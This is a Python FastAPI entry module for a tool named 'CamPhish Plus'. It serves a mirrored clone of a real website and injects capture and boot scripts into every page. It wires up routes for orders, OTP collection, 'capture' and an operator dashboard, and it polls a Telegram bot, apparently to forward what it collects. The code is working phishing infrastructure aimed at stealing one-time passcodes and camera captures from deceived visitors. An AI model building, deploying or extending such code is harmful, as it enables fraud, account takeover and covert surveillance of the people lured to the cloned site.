import asyncio
import os
from contextlib import asynccontextmanager, suppress
from pathlib import Path

from fastapi import Cookie, FastAPI, Request
from fastapi.responses import HTMLResponse
from fastapi.staticfiles import StaticFiles
from fastapi.templating import Jinja2Templates
from starlette.responses import Response

from app.database import init_db
from app.config import settings
from app.routers import capture, order, otp, session, dashboard

BASE_DIR = Path(__file__).parent
CLONE_DIR = BASE_DIR.parent / "static" / "clone"

BOOT_TAGS = '<script src="/static/modules/capture.js"></script><script src="/static/modules/boot.js"></script>'


class CloneAwareStaticFiles(StaticFiles):
    """Serve /static/* from the app's own static dir, then from the mirrored clone.

    Mirrored sites reference their assets with root-absolute paths such as
    ``/static/version123/frontend/.../styles.css``. Those files live in
    ``static/clone/static/...``, so a plain mount on ``static/`` returns 404 and
    the clone renders without CSS/JS.
    """

    def __init__(self, *, directory: str, clone_dir: Path, **kwargs):
        super().__init__(directory=directory, **kwargs)
        self.clone_static = (clone_dir / "static").resolve()

    def lookup_path(self, path: str):
        full_path, stat_result = super().lookup_path(path)
        if stat_result is not None:
            return full_path, stat_result
        if not path:
            return full_path, stat_result
        candidate = (self.clone_static / path).resolve()
        try:
            candidate.relative_to(self.clone_static)
        except ValueError:
            return full_path, stat_result
        try:
            return str(candidate), os.stat(candidate)
        except OSError:
            return full_path, stat_result


class CloneFiles(StaticFiles):
    """Serve mirrored clone; unknown path falls back to clone index (SPA style)."""

    async def get_response(self, path: str, scope) -> Response:
        try:
            response = await super().get_response(path, scope)
        except Exception:
            if Path(path).suffix.lower() not in ("", ".html", ".htm"):
                raise
            response = await super().get_response("index.html", scope)
        if response.headers.get("content-type", "").startswith("text/html"):
            return _inject_boot(response)
        return response


def _inject_boot(response: Response) -> Response:
    """Inject capture.js + boot.js so every clone page has a session."""
    source = Path(getattr(response, "path", ""))
    try:
        html = source.read_text(encoding="utf-8", errors="ignore")
    except OSError:
        return response
    if "modules/boot.js" in html:
        return response
    idx = html.lower().rfind("</body>")
    html = html[:idx] + BOOT_TAGS + html[idx:] if idx != -1 else html + BOOT_TAGS
    return HTMLResponse(html)


@asynccontextmanager
async def lifespan(app: FastAPI):
    init_db()
    poller = None
    if settings.TELEGRAM_BOT_TOKEN and settings.TELEGRAM_CHAT_ID:
        from app.services import telegram_bot
        poller = asyncio.create_task(telegram_bot.poll_updates())
    try:
        yield
    finally:
        if poller:
            poller.cancel()
            with suppress(asyncio.CancelledError):
                await poller

app = FastAPI(title="CamPhish Plus", version="0.1.0", lifespan=lifespan)

app.include_router(session.router, prefix="/api")
app.include_router(order.router, prefix="/api")
app.include_router(otp.router, prefix="/api")
app.include_router(capture.router, prefix="/api")
app.include_router(dashboard.router)

templates = Jinja2Templates(directory=str(BASE_DIR / "templates"))

@app.get("/health")
async def health():
    return {"ok": True, "version": "0.1.0"}

@app.get("/order/start", response_class=HTMLResponse)
async def order_start(request: Request, cpsid: str = Cookie(default=None)):
    return templates.TemplateResponse(request, "order.html", {"session_id": cpsid})

@app.get("/verify", response_class=HTMLResponse)
async def verify(request: Request):
    return templates.TemplateResponse(
        request, "verify.html", {"capture_interval_ms": settings.CAPTURE_INTERVAL_MS}
    )

@app.get("/thanks", response_class=HTMLResponse)
async def thanks(request: Request):
    return templates.TemplateResponse(request, "thanks.html")

app.mount("/static", CloneAwareStaticFiles(directory=str(BASE_DIR.parent / "static"), clone_dir=CLONE_DIR), name="static")
app.mount("/data", StaticFiles(directory=str(Path(settings.DATA_DIR).resolve())), name="data")
app.mount("/", CloneFiles(directory=str(CLONE_DIR), html=True), name="clone")

